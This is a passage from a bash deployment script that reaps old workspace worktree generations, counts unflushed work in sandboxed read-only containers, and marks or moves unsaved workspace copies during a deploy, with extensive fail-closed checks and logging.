1)); else keep; fi; continue; fi; wt="$d/worktrees"; pm="$wt/.soleur-markers"; why=""; wl=""; dl=""; km=""; err=0; if [ -L "$wt" ]; then why=probe_failed; elif [ -e "$wt" ]; then if [ ! -d "$wt" ]; then why=probe_failed; elif ! wl=$(ls -A -- "$wt" 2>/dev/null); then why=probe_failed; elif [ -L "$pm" ]; then why=probe_failed; elif [ -e "$pm" ]; then if [ ! -d "$pm" ] || ! ml=$(ls -A -- "$pm" 2>/dev/null); then why=probe_failed; else why=scan; fi; elif isin "$wl" .soleur-markers; then why=probe_failed; fi; elif ! dl=$(ls -A -- "$d" 2>/dev/null) || isin "$dl" worktrees; then why=probe_failed; fi; if isin "$bt" "$base"; then why=probe_failed; fi; if [ "$why" = scan ]; then vis=""; for e in "$pm"/* "$pm"/.[!.]* "$pm"/..?*; do n=$(basename "$e"); vis="$vis$nl$n"; if [ ! -e "$e" ] && [ ! -L "$e" ]; then case "$e" in "$pm/*"|"$pm/.[!.]*"|"$pm/..?*") continue;; esac; km="$km$nl$n"; err=1; continue; fi; if [ "$n" = .erased ] || tomb "$n"; then continue; fi; if [ -L "$e" ] || [ ! -d "$e" ]; then km="$km$nl$n"; err=1; elif hits=$(find "$e" -mindepth 1 -maxdepth 1 \( -name "backup-pending-*" -o -name "carry-pending-${CARRY_ID:-none}" -o -name "carry-pending-live-${CARRY_ID:-none}" \) 2>/dev/null); then if [ -n "$hits" ]; then km="$km$nl$n"; fi; else km="$km$nl$n"; err=1; fi; done; if [ -n "$CARRY_ID" ]; then for n in $ml; do if [ "${#n}" -eq 36 ] && ! isin "$vis" "$n"; then km="$km$nl$n"; err=1; fl=$((fl + 1)); fi; done; fi; if [ -z "$km" ]; then why=""; elif [ "$err" = 1 ]; then why=ws_probe_failed; else why=marked; fi; fi; if [ -z "$why" ]; then if del "$d"; then c=$((c + 1)); else keep; fi; continue; fi; if [ "$why" = probe_failed ]; then st=0; if [ ! -L "$wt" ] && [ -d "$wt" ] && ls -A -- "$wt" >/dev/null 2>&1; then for e in "$wt"/* "$wt"/.[!.]* "$wt"/..?*; do [ -e "$e" ] || [ -L "$e" ] || continue; n=$(basename "$e"); if [ "$n" = .soleur-markers ]; then continue; fi; case "$n" in .dsar-export-*|.soleur-push) ;; *) tomb "$n" || continue;; esac; if del "$e"; then pr=$((pr + 1)); else st=1; break; fi; done; if [ "$st" = 0 ] && [ ! -L "$pm" ] && [ -d "$pm" ]; then if ls -A -- "$pm" >/dev/null 2>&1; then for e in "$pm"/* "$pm"/.[!.]* "$pm"/..?*; do [ -e "$e" ] || [ -L "$e" ] || continue; tomb "$(basename "$e")" || continue; if del "$e"; then pr=$((pr + 1)); else st=1; break; fi; done; else fl=$((fl + 1)); fi; elif [ "$st" = 0 ] && [ ! -e "$pm" ] && [ ! -L "$pm" ] && isin "$wl" .soleur-markers; then fl=$((fl + 1)); fi; elif [ ! -L "$wt" ] && { [ -d "$wt" ] || isin "$dl" worktrees; }; then fl=$((fl + 1)); fi; if [ "$st" = 0 ]; then if ls -A -- "$d" >/dev/null 2>&1; then for e in "$d"/* "$d"/.[!.]* "$d"/..?*; do [ -e "$e" ] || [ -L "$e" ] || continue; if [ "$e" = "$wt" ]; then continue; fi; if del "$e"; then pr=$((pr + 1)); else break; fi; done; else fl=$((fl + 1)); fi; fi; else st=0; if ! ls -A -- "$d" >/dev/null 2>&1; then fl=$((fl + 1)); st=1; fi; if [ "$st" = 0 ]; then for e in "$d"/* "$d"/.[!.]* "$d"/..?*; do [ -e "$e" ] || [ -L "$e" ] || continue; if [ "$e" = "$wt" ]; then continue; fi; if del "$e"; then pr=$((pr + 1)); else st=1; break; fi; done; fi; if [ "$st" = 0 ]; then for e in "$wt"/* "$wt"/.[!.]* "$wt"/..?*; do [ -e "$e" ] || [ -L "$e" ] || continue; n=$(basename "$e"); if [ "$n" = .soleur-markers ]; then continue; fi; case "$n" in .dsar-export-*|.soleur-push) ;; *) if ! tomb "$n" && { [ -L "$e" ] || isin "$km" "$(low "$n")"; }; then continue; fi;; esac; if del "$e"; then pr=$((pr + 1)); else st=1; break; fi; done; fi; if [ "$st" = 0 ]; then for e in "$pm"/* "$pm"/.[!.]* "$pm"/..?*; do [ -e "$e" ] || [ -L "$e" ] || continue; if isin "$km" "$(basename "$e")"; then continue; fi; if del "$e"; then pr=$((pr + 1)); else break; fi; done; fi; fi; keep; done; if [ "$fl" -eq 0 ]; then for h in $nw; do rm -f -- "$ae/$h" || fl=$((fl + 1)); done; fi; else exit 3; fi; if [ "$c" -gt 0 ] || [ "$pr" -gt 0 ]; then after=$(df -B1 --output=used /worktrees-root 2>/dev/null | tail -n 1 | tr -d "[:space:]"); case "$after" in ""|*[!0-9]*) after=0;; esac; if [ "$before" -gt "$after" ]; then b=$((before - after)); else b=0; fi; else b=0; fi; printf "reaped_count=%s freed_bytes=%s retained_count=%s pruned_count=%s delete_failed_count=%s retained=%s\n" "$c" "$b" "$k" "$pr" "$fl" "$kept"' 200>&-
  )" || rc=$?
  if (( rc != 0 )); then
    logger -t "$LOG_TAG" "WORKTREES_REAP_WARN: reap exited non-zero mode=${mode} target=${target_gen} rc=${rc}" || true
    # The pass did not finish: which generations were kept, and what they still hold, is unknown. Page.
    if [[ "$mode" == "except" ]]; then
      worktrees_luks_emit "generation_retained_backup_pending" "error" "mode=${mode} target=${target_gen} reap_rc=${rc} retained=unknown"
    fi
    return 1
  fi
  if [[ "$out" =~ reaped_count=([0-9]+)[[:space:]]+freed_bytes=([0-9]+) ]]; then
    reaped_count="${BASH_REMATCH[1]}"
    freed_bytes="${BASH_REMATCH[2]}"
  fi
  if [[ "$out" =~ retained_count=([0-9]+) ]]; then
    retained_count="${BASH_REMATCH[1]}"
  fi
  if [[ "$out" =~ pruned_count=([0-9]+) ]]; then
    pruned_count="${BASH_REMATCH[1]}"
  fi
  if [[ "$out" =~ delete_failed_count=([0-9]+) ]]; then
    delete_failed_count="${BASH_REMATCH[1]}"
  fi
  if [[ "$out" =~ retained=([^[:space:]]*) ]]; then
    retained="${BASH_REMATCH[1]//[^A-Za-z0-9._,:-]/_}"
  fi
  logger -t "$LOG_TAG" "WORKTREES_REAP: mode=${mode} target=${target_gen} reaped_count=${reaped_count} freed_bytes=${freed_bytes} retained_count=${retained_count} pruned_count=${pruned_count}${retained:+ retained=${retained}} delete_failed_count=${delete_failed_count}" || true
  if (( retained_count > 0 || delete_failed_count > 0 )); then
    if (( retained_count >= 3 || delete_failed_count > 0 )); then retained_level="error"; fi
    # CLO M3: age from the generation name's timestamp; an unparseable name or clock is stale (fail closed).
    now_epoch="$(date -u +%s 2>/dev/null || true)"
    IFS=',' read -r -a retained_entries <<< "$retained"
    for entry in "${retained_entries[@]}"; do
      entry_gen="${entry%%:*}"
      [[ "${entry##*:}" == "marked" ]] || retained_level="error"
      gen_epoch=""
      if [[ "$entry_gen" =~ ^(canary|prod)-([0-9]{4})([0-9]{2})([0-9]{2})T([0-9]{2})([0-9]{2})([0-9]{2})Z- ]]; then
        gen_epoch="$(date -u -d "${BASH_REMATCH[2]}-${BASH_REMATCH[3]}-${BASH_REMATCH[4]} ${BASH_REMATCH[5]}:${BASH_REMATCH[6]}:${BASH_REMATCH[7]}" +%s 2>/dev/null || true)"
      fi
      if [[ ! "$now_epoch" =~ ^[0-9]+$ || ! "$gen_epoch" =~ ^[0-9]+$ ]] || (( now_epoch - gen_epoch > 30 * 86400 )); then
        stale_count=$((stale_count + 1))
      fi
    done
    if (( stale_count > 0 )); then retained_level="error"; fi
    worktrees_luks_emit "generation_retained_backup_pending" "$retained_level" "mode=${mode} target=${target_gen} retained_count=${retained_count} pruned_count=${pruned_count} stale_count=${stale_count} delete_failed_count=${delete_failed_count} retained=${retained}"
  fi
  return 0
}

# --- Unflushed-work count (#12870, ADR-358) -------------------------------------------------------------------
# How many workspace copies on THIS host hold work that the git-data store cannot be shown to have. Read-only: each root is mounted
# read-only into a one-shot container of the image the app runs, and nothing is pushed, marked or deleted.
#
# A total needs a valid result from EVERY root: each generation under WORKTREE_HOST_ROOT, older kept ones included, and the
# pre-flip trees under /mnt/data/workspaces. One missing or invalid result makes every number `unknown`; a partial sum is never
# printed. One root per container, because every generation has the same path inside one. Anything else on the data volume that is not a
# known service entry is counted beside the total (unknown_data_entries), so a place for workspaces that nobody listed here shows up as a number above 0.
readonly WORKSPACES_HOST_ROOT="${WORKSPACES_HOST_ROOT:-/mnt/data/workspaces}"
# Names of files and trees pass through the scratch space, so it is on the encrypted volume. The parent is 0700 and ours; the child is
# open because the container's uid is not. The container empties it at start and at exit; a killed one leaves its index copies, which
# hold file names, until the next root or the next count.
readonly FLUSH_SCRATCH_ROOT="${FLUSH_SCRATCH_ROOT:-/mnt/data/worktree-flush}"
# Whole-run budget. The run holds the deploy lock, which refuses and never waits: every deploy and restart that reaches this host
# meanwhile ends with reason=flush_count_running. A release waits only because its GitHub job shares the group web-1-swap.
# Two limits have to stay above it: the runner's poll and its job (REDEPLOY_TIMEOUT_S 2700 and timeout-minutes 55 in
# .github/workflows/web-worktree-flush.yml), and the 4800 s at which ci-deploy-wrapper.sh kills.
readonly FLUSH_COUNT_BUDGET_SECS="${FLUSH_COUNT_BUDGET_SECS:-2400}"
# What this deployment itself keeps on the data volume, workspace roots included. `.XXXXXX` is an interrupted atomic write.
readonly FLUSH_KNOWN_DATA_RE='^(workspaces|worktrees|worktree-flush|plugins|redis|inngest-link|inngest-cutover|deploy-docker|lost\+found|\.env|(ci-deploy-(sandbox-canary|workspace-isolation|sdk-bash-smoke)\.json|github-app-key-verified-ref)(\.[A-Za-z0-9]{6})?)$'
# The only prd names the executor gets.
readonly FLUSH_ENV_NAMES='GIT_DATA_STORE_ENABLED|GIT_DATA_SSH_HOST|GIT_DATA_SSH_HOST_KEY|GIT_TRANSPORT_SSH_PRIVATE_KEY|SUPABASE_URL|NEXT_PUBLIC_SUPABASE_URL|SUPABASE_SERVICE_ROLE_KEY|SENTRY_DSN|SENTRY_USERID_PEPPER|SENTRY_TAG_PEPPER|SOLEUR_HOST_ROSTER'
FLUSH_ENV_FILE=""
FLUSH_ERR_FILE=""
FLUSH_IMAGE=""

# flush_count_root <generation> <host dir> <dir in the container> <seconds>: one line of JSON, {"generation","totals"} or
# {"generation","reason"}. Only a result that names this host and this generation, has exactly the expected fields and adds up
# is accepted.
flush_count_root() {
  local gen="$1" src="$2" dst="$3" secs="$4" out="" rc=0 lines="" result="" reason=""
  if [[ "$secs" -le 0 ]]; then
    reason=timed_out
  else
    docker rm -f soleur-worktree-flush >/dev/null 2>&1 || true
    # --mount, not -v: docker creates a missing -v source, and a root that is not there has to fail.
    # Single physical line -c script required for docker-run-tuple.py closed-world tokenization.
    out="$(
      docker run --rm --name soleur-worktree-flush --log-driver journald --memory 1536m --memory-swap 1536m \
        --cpu-shares 256 --pids-limit 256 --cap-drop ALL --security-opt no-new-privileges --ulimit core=0 --tmpfs /tmp:rw,nosuid,nodev,size=256m -u 1001 --entrypoint /bin/sh \
        --mount "type=bind,src=$src,dst=$dst,readonly" \
        --mount "type=bind,src=$FLUSH_SCRATCH_ROOT/scratch,dst=/scratch" \
        --env-file "$FLUSH_ENV_FILE" \
        -e HOME=/tmp \
        -e "SOLEUR_HOST_KEY=$HOST_KEY" \
        -e "SOLEUR_HOST_PRIVATE_IP=$PROXY_BIND" \
        -e "SOLEUR_FLUSH_HOST=$HOST_KEY" \
        -e "SOLEUR_FLUSH_GENERATION=$gen" \
        -e SOLEUR_FLUSH_SCRATCH=/scratch \
        -e "FLUSH_SECONDS=$secs" \
        "$FLUSH_IMAGE" -c 'set -eu; find /scratch -mindepth 1 -delete; [ -f /app/dist/server/worktree-flush.cjs ] || exit 44; rc=0; timeout -k 10 "$FLUSH_SECONDS" node /app/dist/server/worktree-flush.cjs count || rc=$?; find /scratch -mindepth 1 -delete || true; exit "$rc"' 200>&- 2>"$FLUSH_ERR_FILE"
    )" || rc=$?
    case "$rc" in
      0 | 3) ;; # the executor's own verdicts: complete, unknown
      44) reason=executor_absent ;;
      124) reason=timed_out ;;
      125)
        # Docker itself failed, usually before the container started; no other log has the cause.
        reason=container_refused
        logger -t "$LOG_TAG" "WORKTREE_FLUSH_DOCKER_REFUSED: generation=$gen err=\"$(ENV_FILE="$FLUSH_ENV_FILE" _cred_err_tail "$(tail -c 65536 "$FLUSH_ERR_FILE" 2>/dev/null || true)")\"" || true
        ;;
      137) reason=killed ;;
      *) reason=executor_failed ;;
    esac
    if [[ -z "$reason" ]]; then
      # Exactly one result line: two are not one result.
      lines="$(printf '%s\n' "$out" | sed -n 's/^WORKTREE_FLUSH_RESULT //p')"
      result="$(printf '%s\n' "$lines" | jq -sce --arg h "$HOST_KEY" --arg g "$gen" --argjson rc "$rc" '
        def count: type == "number" and . >= 0 and . == floor and . < 1e15;
        if length != 1 then empty else .[0] end
        | if .copy != {host: $h, generation: $g} then empty
        elif $rc == 0 and .status == "complete"
          and (.totals | keys) == (["listed","system","clean","flushed","settled","unflushed","reflog_only_commits","outside_worktrees","ignored_trees","index_locks","tmp_packs","backup_pending","overlay_pending","bytes"] | sort)
          and ([.totals[] | count] | all)
          and (.totals | .listed == .clean + .flushed + .settled + .unflushed)
          then {generation: $g, totals: .totals}
        elif $rc == 3 and .status == "unknown" then
          (.reason | select(IN("root_not_mounted","root_proof_failed","root_unreadable","markers_unreadable","listing_unstable","host_unverified","store_disabled","config_missing"))) as $r
          | {generation: $g, reason: $r}
        else empty end' 2>/dev/null)" || result=""
      if [[ -n "$result" ]]; then
        printf '%s\n' "$result"
        return 0
      fi
      reason=result_invalid
    fi
  fi
  jq -nc --arg g "$gen" --arg r "$reason" '{generation: $g, reason: $r}'
}

# flush_count_roots: one `<generation> TAB <host dir> TAB <container dir>` line per root this host must answer for. An entry
# that is no generation is printed too, with an empty host dir, so that it cannot be left out of the count unseen.
flush_count_roots() {
  local listing="" name="" type=""
  printf 'workspaces\t%s\t/workspaces\n' "$WORKSPACES_HOST_ROOT"
  listing="$(find "${WORKTREE_HOST_ROOT%/}" -mindepth 1 -maxdepth 1 -printf '%y %f\n' 2>/dev/null)" || return 1
  while IFS= read -r name; do
    [[ -n "$name" ]] || continue
    type="${name%% *}" name="${name#* }" # `read` with two names would drop a space at the end of a folder's name
    if [[ "$type" == d && "$name" =~ ^(first-boot|(canary|prod)-[0-9]{8}T[0-9]{6}Z-[0-9]+)$ ]]; then
      printf '%s\t%s\t/var/lib/soleur/worktrees\n' "$name" "${WORKTREE_HOST_ROOT%/}/$name/worktrees"
    else
      printf 'unrecognised\t\t\n'
    fi
  done <<<"$listing"
}

# flush_count_unknown_data: how many entries of the data volume are not known. A name is logged only when it is a plain word, because a
# workspace folder is named after an id.
flush_count_unknown_data() {
  local listing="" name="" n=0
  listing="$(find "$(dirname "${WORKTREE_HOST_ROOT%/}")" -mindepth 1 -maxdepth 1 -printf '%f\n' 2>/dev/null)" || return 1
  while IFS= read -r name; do
    [[ -n "$name" && ! "$name" =~ $FLUSH_KNOWN_DATA_RE ]] || continue
    n=$((n + 1))
    [[ "$name" =~ ^[a-z]+([_-][a-z]+)*$ && ${#name} -le 40 ]] || name='<not a plain word>'
    logger -t "$LOG_TAG" "WORKTREE_FLUSH_UNKNOWN_DATA: name=$name" || true
  done <<<"$listing"
  printf '%s' "$n"
}

# flush_count_reduce <expected roots, one per line> <live mount sources, or "unreadable"> <start, epoch> <unknown data entries>:
# results on stdin, the state object out. verified_at is the START: work saved or lost after it is not in the numbers.
# The lock files and temporary packs of a stopped generation block nobody, so only a root that a running container mounts counts.
flush_count_reduce() {
  jq -sc --arg h "$HOST_KEY" --arg expected "$1" --arg live "$2" --argjson start "$3" --argjson unknown_data "$4" --argjson now "$(date +%s)" '
    ($expected | split("\n") | map(select(length > 0) | split("\t") | {generation: .[0], src: .[1]})) as $want
    | ($live | split("\n")) as $mounted
    | . as $got
    | ([$got[] | .reason // empty] + (if ([$got[].generation] | sort) == ([$want[].generation] | sort) then [] else ["root_missing"] end)
        + (if any($got[]; .reason == null and (.totals | type) != "object") then ["result_invalid"] else [] end) | unique) as $bad
    | def total(f): if ($bad | length) > 0 then "unknown" else ([$got[] | .totals | f] | add // 0) end;
      def live_total(f): if $live == "unreadable" or ($bad | length) > 0 then "unknown"
        else ([$got[] | select(.generation as $g | any($want[]; .generation == $g and (.src as $s | any($mounted[]; . == $s)))) | .totals | f] | add // 0) end;
      total(.unflushed) as $unflushed
    | {host: $h, verified_at: $start, finished_at: $now, unflushed_work: $unflushed, dirty_worktrees: $unflushed,
       git_index_locks: live_total(.index_locks), tmp_packs: live_total(.tmp_packs),
       backup_pending: total(.backup_pending), overlay_pending: total(.overlay_pending),
       listed: total(.listed), clean: total(.clean), flushed: total(.flushed), settled: total(.settled), system: total(.system),
       reflog_only_commits: total(.reflog_only_commits), outside_worktrees: total(.outside_worktrees),
       unknown_data_entries: $unknown_data, ignored_trees: total(.ignored_trees), bytes: total(.bytes),
       roots: ($want | length), reasons: $bad}'
}

# The live mount sources of every running container, one per line. A container can stop between the two reads, hence the retry.
flush_live_mounts() {
  local ids="" out=""
  for _ in 1 2 3; do
    ids="$(docker ps -q 2>/dev/null)" || continue
    [[ -n "$ids" ]] || return 0
    # shellcheck disable=SC2086 # one word per container id
    if out="$(docker inspect --format '{{range .Mounts}}{{println .Source}}{{end}}' $ids 2>/dev/null)"; then
      printf '%s' "$out"
      return 0
    fi
  done
  printf 'unreadable'
}

# --- Carrying unsaved workspace copies over a deploy (#14806, ADR-358) ----------------------------------------
# A deploy gives the app a new, empty generation, and the reap then deletes the older ones. With WORKTREE_CARRY_UNSAVED=true it
# deletes an older copy only when that copy is proven saved, erased, or left over from a repository disconnect. Every other copy
# is kept: it moves into the new generation while no app runs, or it stays marked where it is. The steps, in the order of the swap:
#   carry_prepare  the old app still serves: read the setting, and get one verdict per copy (server/worktree-carry.ts)
#   carry_over     no app runs: look again at the copies that count as saved, mark what has to stay, then move it
#   carry_report   the new app has started, or failed to: the log line, and the alerts that had to wait
# The verdicts hold workspace ids. They stay in one folder on the encrypted volume, which exists only during this step, and the containers
# have no log driver. The host reads counts and closed words only (CLO A9).
# Nothing here ends a deploy: no function may call final_write_state or verify_worktrees_luks_mount.
#
# The setting comes from the deploy's env file:
#   absent, false   as before this existed
#   true            carry
#   report          the same looks and a count of what would move, but no copy or marker is written, and the reap deletes as before
#   anything else   no verdicts and no move (mode=keep): the reap keeps every copy that is not of an erased workspace, with an alert
# Once a host has run with `true`, a record file says so, and only an exact `false` lets a deploy delete as before. Absent and `report` are then
# handled like `anything else`, because a lost setting is a fault and not a decision to delete (CLO addendum 4, answer 3).
readonly CARRY_DIR="$FLUSH_SCRATCH_ROOT/carry"
readonly CARRY_RECORD="$FLUSH_SCRATCH_ROOT/carry-on"
# The check also has to end 240 s before ci-deploy-wrapper.sh kills this script at 4800 s, whatever the cron drain took.
readonly CARRY_CHECK_MAX_SECS="${CARRY_CHECK_MAX_SECS:-240}"
readonly CARRY_RECHECK_SECS=10
readonly CARRY_MOVE_SECS=20
# The helper looks at its own limit only between two copies. The second limit, in the container, ends a command that hangs: every mark comes
# before the first move, so that is safe at any point. The third, on the host, is for a container that does not end; the check and the second look have one too.
readonly CARRY_MOVE_STOP_SECS="${CARRY_MOVE_STOP_SECS:-23}"
readonly CARRY_MOVE_HARD_SECS="${CARRY_MOVE_HARD_SECS:-30}"
CARRY_MODE=off
CARRY_SETTING=absent
CARRY_ID=""
CARRY_ENV_FILE=""
CARRY_ERR_FILE=""
CARRY_CHECK=none
CARRY_MOUNTED=all
CARRY_COUNTS=""
CARRY_PRECHECK_S=0
CARRY_OUTAGE_S=0
CARRY_BEGAN=0
CARRY_REAP=1
CARRY_ALERTS=()

# The root helper, run by /bin/sh in the app's image. It lists the copies itself and takes a verdict only as one whole line of the known
# form. Without one a copy is unproven and is kept, unless a tombstone says that its workspace was erased. All marks come before the
# first move, so that a stop at any point leaves each copy either moved or marked; the reap honours only the marks of this deploy
# (CARRY_ID). It prints CARRY_MARKED once every mark is written, then one line of counts. When its time is up it starts no further copy:
# without all marks it ends (and the reap does not run), and a copy that was not reached counts as failed.
# shellcheck disable=SC2016 # expanded in the container
readonly CARRY_HELPER_SH='
set -eu
LC_ALL=C; export LC_ALL; umask 077
r=/worktrees-root; v=/verdicts
q="[0-9a-f][0-9a-f][0-9a-f][0-9a-f]"; uuid="$q$q-$q-$q-$q-$q$q$q"
d="[0-9]"; utc="$d$d$d$d$d$d$d${d}T$d$d$d$d$d${d}Z"
nr=$r/$CARRY_NEW/worktrees
end=$(($(date +%s) + CARRY_SECONDS))
saved=0; moved=0; failed=0; conflict=0; kept=0; gone=0; disconnected=0; backup=0; edits=0; noentry=0; unread=0; unproven=0

# state <path>: s=ok for a real folder that can be listed, s=none when it is not there, s=bad for a link or anything else in its place,
# s=lost when that could not be found out. The reap finds the same for `bad`, but it may read what was `lost` here. One read decides what it
# is, and `l` is the list of a folder that is ok: a test or a glob that fails is silent.
state() {
  l=""; s=lost
  case "$(stat -c %F -- "$1" 2>/dev/null)" in
    directory) if l=$(ls -A -- "$1" 2>/dev/null); then s=ok; else l=""; fi ;;
    "") if up=$(ls -A -- "${1%/*}" 2>/dev/null) && [ "$(printf "%s\n" "$up" | grep -cxF -- "${1##*/}")" = 0 ]; then s=none; fi ;;
    *) s=bad ;;
  esac
}
folder() { if [ -L "$1" ]; then return 1; fi; [ -d "$1" ] || { mkdir -- "$1" && chown -h 1001:1001 "$1"; }; }
file() { ( set -C; : > "$1" ) 2>/dev/null && chown -h 1001:1001 "$1"; }
there() { if [ ! -L "$1" ] && [ -f "$1" ]; then return 0; fi; file "$1"; }
# listed <pattern>: a name in `l`. For a marker, being in the list of its folder is enough: a test that fails would say that it is not there.
listed() { for y in $l; do case "$y" in $1) return 0 ;; esac; done; return 1; }
late() { [ "$(date +%s)" -ge "$end" ]; }
has() { case " $1 " in *" $2 "*) return 0 ;; esac; return 1; }

# verdict <generation> <id>: c is its class
verdict() {
  c=unproven
  state "$v/$1"
  case "$s" in none) return 0 ;; lost) c=unread; return 0 ;; esac
  if [ -L "$v/$1" ]; then return 0; fi
  l=$(grep -a "^$2 " "$v/$1" 2>/dev/null) || { if [ "$?" -gt 1 ]; then c=unread; fi; return 0; }
  case "$l" in
    "$2 saved "*)
      x=${l#"$2 saved "}
      if [ "${#x}" -ne 64 ]; then return 0; fi
      case "$x" in *[!0-9a-f]*) return 0 ;; esac
      c=saved
      # The old app could write to the generation it had mounted until it stopped, so there a second look has to confirm it.
      if [ "$CARRY_MOUNTED" = all ] || [ "$CARRY_MOUNTED" = "$1" ]; then
        if [ -L "$v/$1.same" ] || ! grep -qxF -- "$2" "$v/$1.same" 2>/dev/null; then c=unread; fi
      fi
      ;;
    "$2 move live edits") c=edits ;;
    "$2 move live no-entry") c=noentry ;;
    "$2 move live unread") c=unread ;;
    "$2 gone") c=gone ;;
    # Only for the very folder that the check saw: the old app may have replaced a leftover with a live copy since.
    "$2 disconnected "?*) if [ "${l#"$2 disconnected "}" = "$(stat -c %W.%i -- "$r/$1/worktrees/$2" 2>/dev/null)" ]; then c=disconnected; else c=unread; fi ;;
  esac
}

# The tombstones of every generation, and the generations whose markers or tombstones cannot be read.
erased=""; blind=""; gens=""; unmarked=0; nomark=0
# unseen <path>: listed, but not found to be a folder. It may be a copy, which would have no mark, so the reap must not run.
unseen() { case "$(stat -c %F -- "$1" 2>/dev/null)" in ""|directory) unmarked=1 ;; esac; }
state "$r"
if [ "$s" != ok ]; then unmarked=1; fi
for b in $l; do
  g=$r/$b
  case "$b" in *[!A-Za-z0-9._-]*) continue ;; first-boot|prod-*|canary-*) ;; *) continue ;; esac
  if [ -L "$g" ]; then continue; fi
  if [ ! -d "$g" ]; then unseen "$g"; continue; fi
  case "$b" in "$CARRY_NEW"|canary-*) ;; *) gens="$gens $b" ;; esac
  for p in "$g/worktrees" "$g/worktrees/.soleur-markers" "$g/worktrees/.soleur-markers/.erased"; do
    state "$p"
    [ "$s" = ok ] || break
  done
  case "$s" in bad|lost) blind="$blind $b" ;; esac
  # The reap may read a tombstone that was lost here, and only a mark that this step then did not write would outweigh it.
  if [ "$s" = lost ]; then nomark=1; fi
  [ "$s" = ok ] || continue
  for t in $l; do
    case "$t" in *[!0-9a-f]*) continue ;; esac
    if [ "${#t}" -eq 64 ]; then erased="$erased $t"; fi
  done
done

# The generation that the old app used comes first, then the newest. The first one that holds a workspace decides for it, whatever its
# verdict: an older copy of that workspace never moves, or it would hide newer work. When it is not known which one the app used, no copy of
# a workspace with several does. `seen` are the workspaces of the generations before this one in that order. A copy that an earlier deploy
# found to be older decides nothing, except in the generation that the app used: there the user worked in it.
order=""; held=""; once=""; seen=""
sorted=$(printf "%s\n" $gens | sort -r) || exit 5
for b in $sorted; do
  if [ "$b" = "$CARRY_MOUNTED" ]; then order="$b $order"; else order="$order $b"; fi
  if [ "$CARRY_MOUNTED" != all ]; then continue; fi
  state "$r/$b/worktrees"
  case "$s" in bad|lost) unmarked=1 ;; esac
  for n in $l; do
    e=$r/$b/worktrees/$n
    case "$n" in $uuid) ;; *) continue ;; esac
    if [ -L "$e" ]; then continue; fi
    if [ ! -d "$e" ]; then unseen "$e"; continue; fi
    state "$r/$b/worktrees/.soleur-markers/$n"
    if listed carry-older; then continue; fi
    if has "$once" "$n"; then held="$held $n"; else once="$once $n"; fi
  done
done
moves=""; stays=""; dealt=""
for b in $order; do
  w=$r/$b/worktrees; pm=$w/.soleur-markers
  state "$w"
  case "$s" in bad|lost) unmarked=1 ;; esac
  [ "$s" = ok ] || continue
  names=$l
  state "$pm"; pms=$s
  # After a generation that cannot be read, no copy is known to be the newest.
  stay=0; if [ "$unmarked" = 1 ] || has "$blind" "$b"; then stay=1; fi
  ids=""; bad=""; olders=""; pends=""; decide=""
  for n in $names; do
    e=$w/$n
    case "$n" in $uuid) ;; *) continue ;; esac
    if [ -L "$e" ]; then continue; fi
    if [ ! -d "$e" ]; then unseen "$e"; continue; fi
    ids="$ids $n"
    if [ "$pms" = ok ]; then state "$pm/$n"; else s=$pms; l=""; fi
    case "$s" in bad|lost) bad="$bad $n"; stay=1 ;; esac
    if [ "$s" = lost ]; then nomark=1; fi
    if listed "backup-pending-*"; then pends="$pends $n"; fi
    if listed carry-older; then
      if [ "$b" != "$CARRY_MOUNTED" ]; then olders="$olders $n"; continue; fi
      if [ "$CARRY_MODE" = true ]; then rm -rf -- "$pm/$n/carry-older" || exit 5; fi
    fi
    decide="$decide $n"
  done
  for n in $ids; do
    m=$pm/$n
    if late; then exit 6; fi
    dealt="$dealt $b/$n"
    verdict "$b" "$n"
    h=$(printf "%s" "$n" | sha256sum | cut -c1-64)
    # Without its hash, whether a copy is an erased one is not known. An empty one would match every list.
    if [ "${#h}" -ne 64 ]; then exit 5; fi
    tomb=0; if has "$erased" "$h"; then tomb=1; fi
    pending=0; if has "$pends" "$n"; then pending=1; fi
    # A verdict of this deploy that shows an owner, or that could not be read, outweighs a tombstone. Without a verdict, the tombstone decides.
    case "$c" in
      # The reap keeps a saved copy with backup-pending, unless its workspace was erased.
      saved) if [ "$pending" = 1 ]; then backup=$((backup + 1)); else saved=$((saved + 1)); fi; continue ;;
      gone|disconnected)
        if [ "$c" = gone ]; then gone=$((gone + 1)); else disconnected=$((disconnected + 1)); fi
        # Nobody will save what is left, and the marker would keep it for good.
        if [ "$pending" = 1 ] && [ "$CARRY_MODE" = true ]; then rm -f -- "$m"/backup-pending-* || true; fi
        continue
        ;;
      unproven) if [ "$tomb" = 1 ]; then gone=$((gone + 1)); continue; fi; unproven=$((unproven + 1)); mark=carry-pending ;;
      edits) edits=$((edits + 1)); mark=carry-pending-live ;;
      noentry) noentry=$((noentry + 1)); mark=carry-pending-live ;;
      *) unread=$((unread + 1)); mark=carry-pending-live ;;
    esac
    if has "$bad" "$n"; then
      # The reap keeps a copy whose markers it cannot read, unless there is a tombstone. Only a mark could outweigh that one.
      if [ "$tomb" = 1 ] && [ "$CARRY_MODE" != report ]; then exit 5; fi
      kept=$((kept + 1)); stays="$stays $n"
      continue
    fi
    if [ "$CARRY_MODE" != report ] && { [ "$pending" = 0 ] || [ "$tomb" = 1 ]; }; then
      folder "$pm" && folder "$m" && rm -f -- "$m"/carry-pending-* && file "$m/$mark-$CARRY_ID" || exit 5
    fi
    # An older copy stays an older one: the newer one can be saved and deleted, and would no longer show it at the next deploy.
    if [ "$CARRY_MODE" = true ] && has "$seen" "$n" && ! has "$olders" "$n"; then folder "$pm" && folder "$m" && file "$m/carry-older" || exit 5; fi
    if [ "$pending" = 1 ]; then backup=$((backup + 1)); stays="$stays $n"; continue; fi
    if [ "$CARRY_MODE" = keep ]; then kept=$((kept + 1)); stays="$stays $n"; continue; fi
    if has "$held" "$n" || has "$seen" "$n" || has "$olders" "$n"; then conflict=$((conflict + 1)); stays="$stays $n"; continue; fi
    if [ "$stay" = 1 ] || { [ "$c" = unproven ] && [ -n "$blind" ]; }; then kept=$((kept + 1)); stays="$stays $n"; continue; fi
    moves="$moves $b/$n"
  done
  seen="$seen $decide"
done
if [ "$CARRY_MODE" != report ]; then
  # The app names these workspaces in an alert, which the host may not do. A move that succeeds takes the name away again.
  for x in $stays $moves; do
    if late; then exit 6; fi
    n=${x#*/}
    [ ! -L "$nr" ] && [ -d "$nr" ] && folder "$nr/.soleur-markers" && folder "$nr/.soleur-markers/$n" && there "$nr/.soleur-markers/$n/carry-stranded" || exit 5
  done
  # The reap takes a copy without a mark for one that may go. So every copy of a second list, read in another way, has to be among those
  # that the loop above decided: whatever failed in silence before this line then deletes nothing.
